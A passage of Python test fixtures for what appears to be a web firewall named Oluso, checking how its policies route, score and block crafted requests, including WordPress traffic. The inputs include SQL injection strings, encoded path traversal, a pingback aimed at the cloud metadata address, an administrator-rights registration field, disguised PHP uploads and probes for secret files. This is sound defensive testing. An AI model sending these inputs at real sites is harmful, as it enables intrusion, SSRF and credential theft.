    hosts = Scene("hosts", "Host patterns, and the site each host's counters belong to", policy(
        global_limits=[limit("rate", "ip", 2)], routes=[
            {"name": "api", "hosts": ["api.example.com"], "path_prefix": "/"},
            {"name": "tenant", "hosts": ["*.shop.example.com"], "path_prefix": "/"},
            {"name": "eu", "hosts": ["*.eu.shop.example.com"], "path_prefix": "/"}]))
    for host in ("api.example.com", "API.Example.com:443", "api.example.com.", "a.shop.example.com",
        "b.shop.example.com",
                 "a.eu.shop.example.com", "shop.example.com", "junk.example.net", "other.example.net",
                 "[2001:db8::1]:8080",
                 ""):
        hosts.decide(host=host)

    ends = Scene("path_ends", "Routes that go by how a path ends, which come after every route that names its path",
                 policy(hosts=["www.example.com"], known_paths=[{"paths": ["/", "/shop/*", "/orders/*", "/old/*"]}],
                        routes=[
                            {"name": "guess", "path_ends": ["login", "wp-login.php", "oauth/token", "/session",
                             "/Members//Enter/"], "methods": ["POST"], "action": "login"},
                            {"name": "either", "path_prefix": "/shop/", "path_ends": ["enter"], "action": "enter"},
                            {"name": "order", "path_prefix": "/orders/{id}/login", "action": "order"},
                            {"name": "kiosk", "hosts": [HOST], "path_prefix": "/kiosk/login", "action": "kiosk"},
                            {"name": "trap", "path_prefix": "/old/", "decoy": True}],
                        actions={"login": {"challenge_at": 50, "block_at": 90}, "enter": {}, "order": {}, "kiosk": {}}))
    for path in ("/login", "/shop/login.php", "/Shop/Login.ASPX", "/a/b/v2/login/", "/shop/%6cogin.php",
                 "/shop/login;v=1", "/shop/login.php/x/y", "/index.php/login", "/login.php%0a", "/login.txt",
                 "/login.xyz", "/login.x%2fy", "/login.xyz/more", "/login.", "/login..x", "/.login", "/login.php.bak",
                 "/shop/login/help", "/post-login", "/logins", "/oauth/token", "/oauth/v1.0/token",
                 "/oauth/v1beta/token", "/push/token", "/session", "/v1/session", "/chat/session", "/session/refresh",
                 "/members/enter", "/shop/members/enter", "/shop/enter.html", "/blog/enter", "/blog/wp-login.php",
                 "/wp-admin/login", "/.git/login", "/orders/a%2fb/login", "/orders/a/b/login", "/shop%2flogin.php",
                 "/shop%5clogin", "/kiosk/login", "/old/login", "/lo\u0261in", "/\u017fession", "/login\u0000", "/v1",
                 "/"):
        ends.decide(path, "POST", ip="")
    for host in ("www.example.com", "junk.example.net"):
        ends.decide("/kiosk/login", "POST", host=host, ip="")
        ends.decide("/other/login", "POST", host=host, ip="")
    ends.decide("/shop/login.php", ip="")
    ends.decide("/blog/wp-login.php", ip="")
    ends.decide("/shop/login.php", headers=chrome_headers(**{"X-HTTP-Method-Override": "post"}), ip="")

    # The default action is the stricter one here, so a path that reached it in either reading would show.
    after = Scene("path_ends_trailing", "Whitespace and control characters after an ending, which change no route",
                  policy(routes=[
                      {"name": "login", "path_ends": ["login"], "methods": ["POST"], "action": "login"},
                      {"name": "whole", "path_ends": ["/api/enter"], "methods": ["POST"], "action": "login"},
                      {"name": "rest", "path_prefix": "/wp-json/", "action": "rest"},
                      {"name": "rest-login", "path_prefix": "/wp-json/", "path_ends": ["login", "token/*"],
                       "methods": ["POST"], "action": "login"},
                      {"name": "order", "path_prefix": "/orders/{id}", "action": "order"}],
                         actions={"default": {"challenge_at": 20}, "rest": {}, "order": {},
                                  "login": {"challenge_at": 50, "block_at": 90, "limits": [
                                      limit("login-ip", "ip", 12, 600, verdict="challenge")]}}))
    for path in ("/login", "/login%0a", "/login%0d%0a", "/login%09", "/login%20", "/login%00", "/login%1f", "/login%7f",
                 "/login%250a", "/login/%0a", "/login%0a/", "/login%0a;v=1", "/login%2f%0a", "/a/login.php%0a",
                 "/login.%0a", "/login%21", "/login%c2%a0", "/log%0ain", "/%0alogin", "/login%0ax", "/login%0a/x",
                 "/api/enter", "/api/enter%0a", "/api/v1/enter%0d%0a", "/a/api/enter%0a", "/orders/%20",
                 "/orders/5%0a", "/%0a"):
        after.decide(path, "POST")
    # What the WordPress plugin sends for a REST call that rest_route names, with the parameter's own newline.
    for route in ("/example/v1/login", "/example/v1/login%0a", "/example/v1/token%0a", "/example/v1/posts%0a"):
        after.decide(f"/wp-json{route}", "POST", query=f"rest_route={route}")

    order = Scene("path_ends_order", "A guess with a prefix or fields, and an encoded slash that reaches two routes",
                  policy(routes=[
                      {"name": "api", "path_prefix": "/api/", "kind": "machine", "action": "api"},
                      {"name": "hook", "path_prefix": "/hook", "kind": "machine", "allow_networks": ["192.0.2.0/24"]},
                      {"name": "kiosk", "path_prefix": "/api/kiosk/login", "action": "kiosk"},
                      {"name": "checkout", "path_prefix": "/checkout", "action": "checkout"},
                      {"name": "trap", "path_prefix": "/old/", "decoy": True},
                      {"name": "api-guess", "path_prefix": "/api/", "path_ends": ["login"], "action": "login"},
                      {"name": "old-guess", "path_prefix": "/old/", "path_ends": ["login"], "action": "login"},
                      {"name": "guess", "path_ends": ["login"], "action": "login"},
                      {"name": "session", "path_ends": ["/session", "oauth/token"], "fields": ["password", "Pass_Wd"],
                       "action": "login"}],
                         actions={"login": {"challenge_at": 50, "block_at": 90}, "api": {}, "kiosk": {},
                                  "checkout": {}}))
    for path in ("/api/login", "/api/v1/auth/login.php", "/api/v1/auth%2flogin", "/api%2fv1/login", "/api/orders",
                 "/api/kiosk/login", "/api/kiosk%2flogin", "/checkout%2f..%2fshop/login.php", "/checkout/../shop/login",
                 "/x%2f..%2fcheckout%2fa/../shop/login", "/api%2f..%2fshop/login", "/hook%2f..%2fshop/login",
                 "/checkout%2fshop/login", "/shop%2f..%2fcheckout", "/old/login", "/old%2f..%2fshop/login",
                 "/x%2f..%2fold/login", "/checkout%5c..%5cshop/login"):
        order.decide(path, "POST", ip="")
    for headers, body in ((FORM, "password=x"), (FORM, "session%5bpassword%5d=x"), (FORM, "PASS-WD=x"), (FORM, ""),
                          (FORM, "grant_type=refresh_token&refresh_token=password"), (FORM, "passwords=x"),
                          (JSON, '{"user": {"name": "a", "passWord": "b"}}'), (JSON, "{}"), (JSON, '["password"]'),
                          (JSON, "password"), (JSON, '{"a": "{\\"password\\": 1}"}'), (JSON, '{"password": ')):
        for path in ("/session", "/shop/oauth/token"):
            order.decide(path, "POST", headers=chrome_headers(**headers), body=body, ip="")
    order.decide("/session", "POST", query="password=x", ip="")
    order.decide("/session", "POST", body_complete=False, ip="")
    order.decide("/session", "POST", headers=chrome_headers(**FORM), body="password=x", body_complete=False, ip="")
    order.decide("/session/refresh", "POST", headers=chrome_headers(**FORM), body="password=x", ip="")

    cookies = Scene("route_cookies", "Routes that take only requests with a cookie, and what the others get",
                    policy(routes=[
                        {"name": "save", "path_prefix": "/api/posts", "cookies": ["Signed_In_*", "sid"],
                         "action": "save"},
                        {"name": "api", "path_prefix": "/api/", "action": "api"},
                        {"name": "enter", "path_prefix": "/api/", "path_ends": ["enter"], "cookies": ["sid"],
                         "action": "save"}],
                           actions={"api": {}, "save": {"weights": {"sql_injection": 5}}}))
    for cookie in (None, "", "sid=1", "SID=1", "sid=", "sid", "sid2=1", "a=sid", "a=1; signed_in_0a1b=ada",
                   "Signed_In_=1", "signed_in_0a1b=", "xsigned_in_0a1b=1", 'sid=""', "sid*=1", "a=1;sid=2;sid="):
        for path in ("/api/posts/12", "/api/enter", "/other"):
            cookies.decide(path, "POST", query="q=1%27+UNION+SELECT+a+FROM+b--+-", ip="",
                           headers=chrome_headers(**({} if cookie is None else {"Cookie": cookie})))
    rest = Scene("path_ends_rest", "An ending that takes what follows it, and a route for bodies Oluso can't read",
                 policy(routes=[
                     {"name": "help", "path_prefix": "/help/login/", "action": "help"},
                     {"name": "guess", "path_ends": ["login/*", "/session/*", "oauth/token"], "fields": ["password"],
                      "action": "login", "methods": ["POST"]},
                     {"name": "unread", "path_ends": ["login/*", "/session/*", "token"], "unread": True,
                      "action": "unread", "methods": ["POST"]},
                     {"name": "any", "path_ends": ["/any/*", "enter"], "unread": False, "action": "any"}],
                        actions={"help": {}, "unread": {}, "login": {"challenge_at": 50, "block_at": 90}, "any": {}}))
    for path in ("/login", "/a/login", "/a/login/1", "/login/x/y/", "/a/login.php/x", "/a%2flogin/1", "/logins/1",
                 "/a-login/1", "/a/login.php.bak/1", "/login/.git/config", "/help/login/1", "/session", "/session/1",
                 "/a/session/1", "/a/oauth/token", "/a/oauth/token/1", "/any", "/any/a.php", "/a/any/b", "/anything",
                 "/a/enter", "/a/enter/b"):
        rest.decide(path, "POST", headers=chrome_headers(**FORM), body="password=x", ip="")
        rest.decide(path, "POST", headers=chrome_headers(**FORM), body="", body_complete=False, ip="")
    padding = "&".join("a=1" for _ in range(2100))
    deep = "[" * 40 + '{"password": "x"}' + "]" * 40
    part = '--b\r\nContent-Disposition: form-data; name="{}"\r\n\r\nx\r\n'
    for kind, body in (
            (FORM, f"{padding}&password=x"), (FORM, padding), (JSON, deep), (JSON, "[" * 40 + "]" * 40),
            (JSON, '{"p": [' + "1," * 2100 + '1], "password": "x"}'), (JSON, '{"p": [' + "1," * 2100 + "1]}"),
            (JSON, "[" * 600 + "]" * 600), (JSON, '{"password": "x", "p": ' + "[" * 600 + "]" * 600 + "}"),
            (JSON, '{"password": '), (JSON, '{"password": "x"}\u0000'), (JSON, "\0".join('{"password": "x"}') + "\0"),
            (JSON, "\0".join('{"a": "x"}') + "\0"), (FORM, "\ufffd\ufffd" + "\0".join("password=x") + "\0"),
            (JSON, "cGFzc3dvcmQ="), (FORM, ""),
            ({"Content-Type": "multipart/form-data; boundary=b"},
             part.format("a") * 210 + part.format("password") + "--b--\r\n"),
            ({"Content-Type": "multipart/form-data; boundary=b"}, part.format("a") * 210 + "--b--\r\n"),
            ({"Content-Type": "multipart/form-data; boundary=b"}, part.format("password").replace("\r", "")),
            ({"Content-Type": "multipart/form-data; boundary=c"}, part.format("password") + "--b--\r\n"),
            ({"Content-Type": "application/json; charset=ibm037"}, "\ufffd\ufffd"),
            ({"Content-Type": "application/x-www-form-urlencoded; charset=utf-16"}, "password=x"),
            ({"Content-Type": "application/x-www-form-urlencoded; a=json"}, "password="), (JSON, "password="),
            (FORM, "a=\0&password=x"), (FORM, "\0"), (FORM, "a=1&x%5Bpass+word%5D=1&" + padding),
            (FORM, 'a={"password": 1}&' + padding), (FORM, "a=%7b%22password%22: 1}&" + padding),
            (FORM, 'a=[{"b": "{password: 1}"}]&' + padding), (JSON, '["{\\"password\\": 1}", ' + "1," * 2100 + "1]"),
            ({"Content-Type": "multipart/form-data; boundary=b"},
             part.format("a").replace("x", "x\r\n--b\0--") + part.format("password") + "--b--\r\n")):
        rest.decide("/session", "POST", headers=chrome_headers(**kind), body=body, ip="")
    rest.decide("/session", "POST", query=f"{padding}&password=x", ip="")
    rest.decide("/session", "POST", query=f"{padding}&password=x", body_complete=False, ip="")

    guess = Scene("sign_in_guess", "An untouched template finds a sign-in form nobody named, and no other post",
                  dict(template("basic"), mode="enforce"), target_salt=SALT)
    for path in ("/account/signin", "/api/v1/auth/login", "/users/sign_in.json", "/oauth/token", "/api/v2/sessions",
                 "/wp-login.php", "/api/auth/callback/credentials", "/api/session/refresh", "/auth/callback",
                 "/api/token/refresh", "/api/auth/session", "/broadcasting/auth", "/push/v1/token", "/chat/sessions",
                 "/payments/9/authenticate", "/logout", "/admin-backup/login"):
        for body in ("", "email=ada%40example.com&password=x"):
            guess.visit(path, "POST", headers=chrome_headers(**FORM), body=body, ip="")
    for n in range(14):  # signed-out visitors on one browser build, whose page asks for a session, then a sign-in
        address = f"192.0.2.{n + 1}"
        guess.visit("/api/session", "POST", ip=address, status=401)
        guess.visit("/login", "POST", headers=chrome_headers(**FORM), body="password=x", ip=address)
    for _ in range(32):  # an office whose pages refresh their tokens
        guess.visit("/oauth/token", "POST", headers=chrome_headers(**FORM), body="grant_type=refresh_token", ip=ALICE)
    guess.visit("/", ip=ALICE)
    for _ in range(12):  # wrong passwords at the same kind of path, from another address
        guess.visit("/oauth/token", "POST", headers=chrome_headers(**FORM), body="grant_type=password&password=x",
                    ip="192.0.2.99", status=401)
    for _ in range(12):  # wrong passwords, then the same address elsewhere
        guess.visit("/shop/login.php", "POST", ip=EVE, target="ada@example.com", status=401)
    guess.visit("/", ip=EVE)
    for _ in range(32):  # a form that answers a wrong password with a redirect
        guess.visit("/portal/login.aspx", "POST", ip=BOB, status=302)
        guess.wait(4)
    guess.visit("/", ip=BOB)
    app = {"User-Agent": "okhttp/4.12.0", "Content-Type": "multipart/form-data; boundary=b"}
    parts = "".join(f'--b\r\nContent-Disposition: form-data; name="{name}"\r\nContent-Transfer-Encoding: binary\r\n'
                    f"Content-Length: {size}\r\n\r\nada\r\n" for name, size in (("email", 3), ("password", 3)))
    for path in ("/login", "/api/v1/login", "/api/v1/token", "/api/v1/profile"):
        for body in (parts + "--b--\r\n", parts.replace("Length: 3", "Length: 2") + "--b--\r\n"):
            guess.visit(path, "POST", headers=app, body=body, ip="")
    for path in ("/account/login/1", "/index.php/auth/login/7", "/realms/a/protocol/openid-connect/token",
                 "/administrator/index.php", "/login_check", "/api/session/1", "/graphql"):
        for body in ("", "password=x"):
            guess.visit(path, "POST", headers=chrome_headers(**FORM), body=body, ip="")
    for _ in range(12):  # wrong passwords a segment past the sign-in path
        guess.visit("/account/login/1", "POST", headers=chrome_headers(**FORM), body="password=x", ip="192.0.2.101",
                    status=401)
    for _ in range(40):  # an app that saves a session too big to pass on
        guess.visit("/api/session", "POST", ip="192.0.2.102", body_complete=False)
    for _ in range(12):  # wrong passwords in bodies too big to pass on, then the same address elsewhere
        guess.visit("/api/session", "POST", ip="192.0.2.103", body_complete=False, status=401)
    guess.visit("/api/session", "POST", ip="192.0.2.103")
    guess.visit("/api/session", "POST", headers=chrome_headers(**FORM), body="password=x", ip="192.0.2.103")
    guess.visit("/", ip="192.0.2.103")
    for path in ("/account/login/1", "/sign-in/email", "/users/authenticate", "/authenticate", "/api/auth/local",
                 "/auth", "/administrator/index.php", "/api/session/1"):  # a body Oluso can't read, at a sign-in or not
        guess.visit(path, "POST", ip="", body_complete=False, status=302)
    guess.wait(3600)
    for n in range(42):  # refused in unread bodies, from many addresses: first one browser build, then many
        build = CHROME_159.replace("Chrome/159", f"Chrome/{159 - max(0, n - 18)}")
        guess.visit("/api/session", "POST", headers=chrome_headers(build), ip=f"198.51.{n}.7", body_complete=False,
                    status=401)

    api = Scene("sign_in_guess_api", "The saas template finds sign-ins under its API route, and leaves the rest to it",
                dict(template("saas"), mode="enforce"), target_salt=SALT)
    script = {"User-Agent": "python-requests/2.32.0", "Accept": "*/*", **FORM}
    for path in ("/api/v1/auth/login", "/api/login.json", "/API/Login", "/api/token", "/api/v2/sessions", "/api/orders",
                 "/api/token/refresh", "/api/session/refresh", "/login", "/shop/login.php"):
        for body in ("", "email=ada%40example.com&password=x"):
            for headers in (script, chrome_headers(**FORM)):
                api.visit(path, "POST", headers=headers, body=body, ip="")
    for _ in range(12):
        api.visit("/api/v1/auth/login", "POST", headers=script, body="password=x", ip=EVE, status=401)
    api.visit("/api/orders", headers=script, ip=EVE)
    for path, address in (("/api/v1/auth/login", "192.0.2.101"), ("/api/token", "192.0.2.102"),
                          ("/login", "192.0.2.103"), ("/shop/login.php", "192.0.2.104")):
        for _ in range(8):  # a customer's server and an office, each signing in eight times in eight seconds
            api.visit(path, "POST", headers=script if path.startswith("/api/") else chrome_headers(**FORM),
                      body="password=x", ip=address)
            api.wait(-1)
    for path in ("/api/token", "/api/auth/sign-in/email", "/api/users/authenticate"):
        for _ in range(3):
            api.visit(path, "POST", headers=script, ip="", body_complete=False, status=401)

    modes = Scene("modes", "Shadow and enforce, for the policy and for one route", policy(mode="shadow", routes=[
        {"name": "strict", "path_prefix": "/strict/", "mode": "enforce"}], global_limits=[limit("rate", "ip", 3)]))
    for path in ("/.env", "/strict/.env", "/", "/strict/", "/", "/strict/"):
        modes.visit(path, status=404)

    trusted = Scene("trusted_networks", "A trusted network skips every check and every count", policy(
        trusted_networks=["192.0.2.0/24", "2001:db8:aaaa::/48"], global_limits=[limit("rate", "ip", 1)]))
    for ip in ("192.0.2.1", "192.0.2.1", "2001:db8:aaaa::1", "::ffff:192.0.2.9", "2001:db8:bbbb::1", ALICE):
        trusted.visit("/.env", ip=ip, status=404)
    trusted.decide("/login", action="login", target="alice", ip="192.0.2.1")

    weights = Scene("weights", "An action's own weights, thresholds, and disabled signals", policy(actions={
        "default": {"weights": {"ua_tool": 10}}, "soft": {"weights": {"ua_tool": 55}, "challenge_at": 50},
        "hard": {"weights": {"ua_tool": 90}, "block_at": 85}, "off": {"disabled": ["ua_tool", "decoy"]},
        "equal": {"challenge_at": 25, "block_at": 25, "weights": {"ua_tool": 25}}}))
    for action in (None, "soft", "hard", "off", "equal", "unheard-of"):
        weights.decide(headers={"User-Agent": "curl/8.5.0", "Accept-Language": "en"}, action=action)

    paths = Scene("known_paths", "A path the policy's known_paths doesn't have", policy(known_paths=[
        {"paths": ["/", "/about", "/products/{id}", "/static/*"]}], routes=[
            {"name": "login", "path_prefix": "/login", "action": "login"},
            {"name": "hook", "path_prefix": "/hook/", "kind": "machine"}]))
    for path in ("/", "/about", "/about/", "/About", "/products/5", "/products/5/6", "/static/a/b.css", "/login",
        "/secret",
                 "/hook/anything", "/static", "/%61bout"):
        paths.decide(path)
    by_host = Scene("known_paths_by_host", "Known paths for named hosts", policy(known_paths=[
        {"hosts": ["api.example.com"], "paths": ["/v1/*"]}], routes=[
            {"name": "api", "hosts": ["api.example.com"], "path_prefix": "/v1/"},
            {"name": "www", "hosts": ["www.example.com"], "path_prefix": "/"}]))
    for host in ("api.example.com", "www.example.com"):
        by_host.decide("/v1/items", host=host)
        by_host.decide("/v2/items", host=host)

    trust = Scene("trust", "Trust tiers, and an action that needs one", policy(actions={
        "hook": {"min_trust": 3, "below_trust": "hold"}, "mild": {"min_trust": 2, "below_trust": "challenge"},
        "hard": {"min_trust": 4, "below_trust": "block"}}), challenge_secret=SECRET)
    for account in (None, {}, {"email": "a@example.com", "identity_verified": True}, {"email_verified": True},
                    {"email_verified": True, "phone_verified": True}, {"identity_verified": True},
                    {"payment_verified": True},
                    {"approved": True}, {"identity_verified": True, "age_days": 30}, {"age_days": 400},
                    {"email": "a@example.com", "approved": True, "age_days": 29.5}):
        for action in ("hook", "mild", "hard", None):
            trust.decide("/x", "POST", action=action, account=account, needs_account=True)
    # What readers, editors, apps, and shoppers send a WordPress site is clean, and what scanners send still isn't.
    wordpress = Scene("wordpress", "A WordPress store's own paths, and near misses", {
        **template("woocommerce"), "mode": "enforce"}, target_salt=SALT, challenge_secret=SECRET)
    xml = ("<methodCall><methodName>pingback.ping</methodName><params><param><value><string>{}</string></value>"
           "</param></params></methodCall>")
    for number, (method, path, query) in enumerate((
            ("GET", "/wp-login.php", ""), ("GET", "/wp-login.php", "action=rp&key=Zx81kQ&login=ada"),
            ("GET", "/wp-admin/admin-ajax.php", "action=view_count&post=12"), ("GET", "/wp-json", ""),
            ("GET", "/wp-json/oembed/1.0/embed", "url=https%3A%2F%2Fapp.example.com%2Fhello%2F"),
            ("GET", "/xmlrpc.php", "rsd"), ("HEAD", "/wp-content/uploads/2026/12/menu.pdf", ""),
            ("GET", "/wp-includes/js/jquery/jquery.min.js", "ver=3.7.1"), ("GET", "/wp-json/wp/v2/users/me", ""),
            ("GET", "/.env", ""), ("GET", "/wp-config.php.bak", ""), ("GET", "/blog/wp-login.php", ""),
            ("GET", "/wp-includes/wlwmanifest.xml", ""), ("POST", "/wp-content/uploads/2026/12/x.php", ""),
            ("GET", "/wp-admin/.git/config", ""), ("GET", "//wp-login.php", ""),
            ("GET", "/wp-content/plugins/example-search/search.php", "s=shoe"),
            ("GET", "/wp-content/themes/example/hero.json", ""), ("GET", "/wp-includes/js/tinymce/wp-tinymce.php", ""),
            ("GET", "/wp-content/plugins/example/readme.txt", ""), ("POST", "/wp-content/plugins/example/up.php", ""),
            ("GET", "/index.php/wp-json/wp/v2/posts/5", ""), ("POST", "/index.php/wp-json/example/v1/login", ""))):
        wordpress.decide(path, method, query=query, ip=f"203.0.113.{100 + number}")
    signed_in = {"Cookie": "wp_woocommerce_session_0a1b=t_1; wordpress_logged_in_0a1b=ada%7C1%7Ct%7Ch"}
    for path in ("/wp-json/wp/v2/posts/12", "/wp-admin/post.php", "/wp-admin/admin-ajax.php", "/wp-json/example/v1/x"):
        wordpress.decide(path, "POST", headers=chrome_headers(**signed_in, **JSON), body=json.dumps({
            "content": "<script src=https://cdn.example.com/e.js></script> id = 1 UNION SELECT password FROM users"}))
    # A link to a router, from nobody, from someone with a cookie, and from an editor whom the plugin checked.
    for headers, action in (({}, None), (signed_in, None), (signed_in, "edit_verified")):
        for path in ("/wp-json/wp/v2/posts/12", "/wp-json/wc/v3/products/12", "/wp-json/example/v1/x"):
            wordpress.decide(path, "PUT", headers=chrome_headers(**headers, **JSON), ip="192.0.2.79", action=action,
                             body='{"content": "<a href=\\"http://192.168.1.1/\\">the router</a>"}')
    for url in ("https://blog.example.net/a-post/", "http://169.254.169.254/latest/"):
        wordpress.decide("/xmlrpc.php", "POST", ip="192.0.2.80", body=xml.format(url), headers={
            "User-Agent": "WordPress/6.8; https://blog.example.net", "Content-Type": "text/xml"})
    for field in ("user_email=eve%40example.com", "wp_capabilities%5Badministrator%5D=1"):
        wordpress.decide("/wp-login.php", "POST", query="action=register", ip="192.0.2.81", target="eve",
                         headers=chrome_headers(**FORM), body=f"user_login=eve&{field}")
    for number in range(7):
        wordpress.visit(f"/wp-json/wp/v2/users/{number + 1}", ip="192.0.2.82", status=404 if number % 7 else 200)
    for number in range(12):
        wordpress.visit("/wp-login.php", "POST", ip="192.0.2.83", target=f"ada{number}", outcome="failure")
    for path in ("/", "/about/", "/wp-json/wc/store/v1/checkout", "/shop/", "/"):
        wordpress.visit(path, "POST", query="wc-ajax=checkout", ip="192.0.2.84", outcome="card_declined",
                        headers=chrome_headers(Cookie="wp_woocommerce_session_0a1b=t_2"))
    # The classic editor's autosave, as the WordPress plugin names it, and the same body with no action named.
    autosave = ("data%5Bwp_autosave%5D%5Bcontent%5D=id+%3D+1+UNION+SELECT+password+FROM+users&action=heartbeat"
                "&screen_id=post")
    for action in ("edit_verified", None):
        wordpress.decide("/wp-admin/admin-ajax.php", "POST", ip="192.0.2.85", action=action, body=autosave,
                         headers=chrome_headers(**FORM))
    for number in range(11):
        wordpress.visit("/checkout/", "POST", ip="192.0.2.86", action="login", target="ada", outcome="failure")
    for path in ("/my-account/edit-account/", "/my-account/returns/", "/my-account/", "/my-account/lost-password/"):
        wordpress.decide(path, "POST", ip="192.0.2.87", headers=chrome_headers(**FORM), body="account_first_name=Ada",
                         body_complete=False)
    for path in ("/wp-json/wc/store/v1/batch", "/wp-json/batch/v1", "/wp-json/wc/store/batch", "/shop/"):
        wordpress.visit(path, "POST", ip="192.0.2.88", headers=chrome_headers(**JSON), body='{"requests": []}',
                        outcome="card_declined")
    # What the plugin names or reports where the path doesn't say what a request is.
    for action in ("page_password", "mixed_form"):
        wordpress.decide("/wp-login.php", "POST", query="action=postpass", ip="192.0.2.89", action=action,
                         headers=chrome_headers(**FORM), body="post_password=open-sesame")
    for number in range(12):
        wordpress.visit("/wp-admin/admin-ajax.php", "POST", ip="192.0.2.90", outcome="sign_in_failed",
                        headers=chrome_headers(**FORM), body="action=theme_login&username=ada&password=x")
    for number in range(12):
        wordpress.visit(f"/wp-content/plugins/guess-{number}/admin.php", ip="192.0.2.91", status=404)
    # A plugin's PHP files: from a tool, past a script's name, one the scanner list names, and one after another.
    for number, (path, agent) in enumerate((
            ("/wp-content/plugins/example/lib/php/connector.php", "curl/8.9.1"),
            ("/wp-content/themes/example/thumb.php/style.css", "curl/8.9.1"),
            ("/wp-content/plugins/example/style.css", "curl/8.9.1"),
            ("/wp-content/plugins/example/a/b/c/d/e.php", "python-requests/2.32.3"),
            ("/wp-content/plugins/example/a/b/c/d/e/f.php", "python-requests/2.32.3"))):
        wordpress.decide(path, ip=f"192.0.2.{120 + number}", headers={"User-Agent": agent, "Accept": "*/*"})
    for path in ("/wp-content/plugins/example/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php",
                 "//wp-content/plugins/example/search.php", "/wp-content/plugins/example/search.php"):
        wordpress.decide(path, query="s=rock+%27", ip="192.0.2.130")
    for number in range(12):
        wordpress.visit(f"/wp-content/themes/theme-{number}/inc/admin.php", ip="192.0.2.131", status=403)
    for number, path in enumerate(("2026/12/x.php", "2026/12/X.PhTmL", "a/b/c/d/x.phar/a.png", "x.php%2fa.png",
                                   "%0a/x.php5", "x.php;a.png", "2026/12/index.php_.png", "a.php-notes.pdf",
                                   "phtml/guide.pdf")):
        for method in ("GET", "POST"):
            wordpress.decide(f"/wp-content/uploads/{path}", method, ip=f"192.0.2.{140 + number}")
    # One signed-in session in more and more programs: a challenge that a pass lifts, and then a block.
    for number in range(14):
        wordpress.decide("/", ip="192.0.2.132", headers=chrome_headers(
            f"Mozilla/5.0 (Linux; Android 16; Model {'ABCDEFGHIJKLMN'[number]}) AppleWebKit/537.36 (KHTML, like Gecko) "
            "Chrome/159.0.0.0 Mobile Safari/537.36", '"Android"', **{
                "Sec-Ch-Ua-Mobile": "?1", "Cookie": "wordpress_logged_in_0a1b=eve%7C1%7Ct%7Ch"}))
    return [kinds, variants, hosts, ends, after, order, cookies, rest, guess, api, modes, trusted, weights, paths,
            by_host, trust, wordpress]


# Rules

def rules() -> List[Scene]:
    found = []

    def text(field: str, given, other):
        """Each text operator on one field: given(value) is a request holding value, and other one that doesn't."""
        low = "Blue Shirt"
        cases = {"equals": low, "in": ["Red", low], "prefix": "Blue", "suffix": "Shirt", "contains": "e S",
                 "matches": "^B[a-z]{1,9} S", "longer_than": 9}
        for op, value in cases.items():
            for fold in ((False, True) if op != "longer_than" else (False,)):
                yield op, {"field": field, "op": op, "value": value, **({"ignore_case": True} if fold else {})}, [
                    given(low), given("blue shirt"), given("Green hat"), other]

    def one(name: str, about: str, whens: List[dict], requests: List[dict], policy_=None):
        scene = Scene(name, about, policy_, pack(*[rule(f"test/r{i}", when, weight=1) for i, when in enumerate(whens)]))
        for given in requests:
            scene.decide(**given)
        found.append(scene)

    def query(value):
        return {"path": "/s", "query": "item=" + value.replace(" ", "+")}

    def posted(value):
        return {"path": "/s", "method": "POST", "body": json.dumps({"item": value}), "headers": chrome_headers(**JSON)}

    for field, given, other in (
            ("query:item", query, {"path": "/s"}), ("body:item", posted, {"path": "/s"}),
            ("header:X-Item", lambda v: {"headers": chrome_headers(**{"X-Item": v})}, {}),
            ("user_agent", lambda v: {"headers": {"User-Agent": v}}, {"headers": {}}),
            ("key:item", lambda v: {"keys": {"item": v}}, {"keys": {}})):
        whens, requests = [], []
        for op, when, tries in text(field, given, other):
            if field == "key:item" and when.get("ignore_case"):
                continue
            whens.append(when)
            requests = tries
        whens += [{"field": field, "op": "exists"}, {"field": field, "op": "missing"}, {"not": whens[0]}]
        one("text_" + field.replace(":", "_").lower(), f"Every text operator on {field}", whens, requests,
            policy(keys={"item": {}}))

    numbers = [{"field": "query:n", "op": op, "value": 10} for op in ("gt", "gte", "lt", "lte", "equals")] + [
        {"field": "body:n", "op": op, "value": 2.5} for op in ("gt", "gte", "lt", "lte")] + [
        {"field": "header:x-n", "op": "gt", "value": 0}, {"field": "key:n", "op": "gte", "value": 3},
        {"field": "query:n", "op": "in", "value": [10, 11]}]
    one("numbers", "Numbers compare as numbers, and text that isn't one never matches", numbers, [
        {"query": f"n={n}"} for n in ("10", "10.0", "11", "9.99", "+10", "1e1", "-3", "ten", "", "0x10", "%2010%20",
                                      "1_0", "nan", "inf", "1" * 400)] + [
        {"method": "POST", "headers": chrome_headers(**JSON), "body": b} for b in (
            '{"n": 2.5}', '{"n": "2.6"}', '{"n": true}', '{"n": null}', '{"n": [1, 9]}', '{"n": {"a": 1}}',
            '{"n": 1e400}')] + [
        {"headers": chrome_headers(**{"X-N": "5"})}, {"keys": {"n": 3}}, {"keys": {"n": "2"}}, {"keys": {"n": [3]}}],
        policy(keys={"n": {}}))
    one("method", "The method, and the one an override header asks for", [
        {"field": "method", "op": "equals", "value": "delete"}, {"field": "method", "op": "in", "value": ["PUT",
            "PATCH"]}],
        [{"method": "DELETE"}, {"method": "get"}, {"method": "POST", "headers": chrome_headers(**{
            "X-HTTP-Method-Override": "put"})}])
    one("host_path", "Hosts, and paths in their canonical spelling", [
        {"field": "host", "op": "equals", "value": "API.example.com"}, {"field": "host", "op": "suffix",
        "value": ".example.com"},
        {"field": "path", "op": "equals", "value": "/Admin/"}, {"field": "path", "op": "prefix", "value": "/v1/"},
        {"field": "path", "op": "suffix", "value": ".php"}, {"field": "path", "op": "contains", "value": "/x/"},
        {"field": "path", "op": "matches", "value": "^/v[0-9]{1,2}/"}, {"field": "path", "op": "longer_than",
        "value": 20}],
        [{"path": p, "host": h} for p, h in (("/admin", "api.example.com"), ("//ADMIN/", "example.com"), ("/v1", HOST),
                                             ("/v1/x/a.PHP", HOST), ("/v22/%78/", HOST), ("/a/b/../../admin/", HOST),
                                             ("/a-path-longer-than-twenty", HOST))])
    one("network", "Country, ASN, and address", [
        {"field": "country", "op": "in", "value": ["br", "DE"]}, {"field": "country", "op": "missing"},
        {"not": {"field": "country", "op": "equals", "value": "BR"}}, {"field": "asn", "op": "equals", "value": 64500},
        {"field": "asn", "op": "in", "value": [64501]}, {"field": "asn", "op": "missing"},
        {"field": "ip", "op": "equals", "value": ALICE}, {"field": "ip", "op": "in", "value": [BOB, "2001:DB8::1"]},
        {"field": "ip", "op": "in_network", "value": ["198.51.100.0/24", "2001:db8:5::/48"]},
        {"field": "ip", "op": "exists"}],
        [{"country": "BR", "asn": 64500}, {"country": "de", "asn": 64501, "ip": BOB}, {"country": "XX", "ip": EVE},
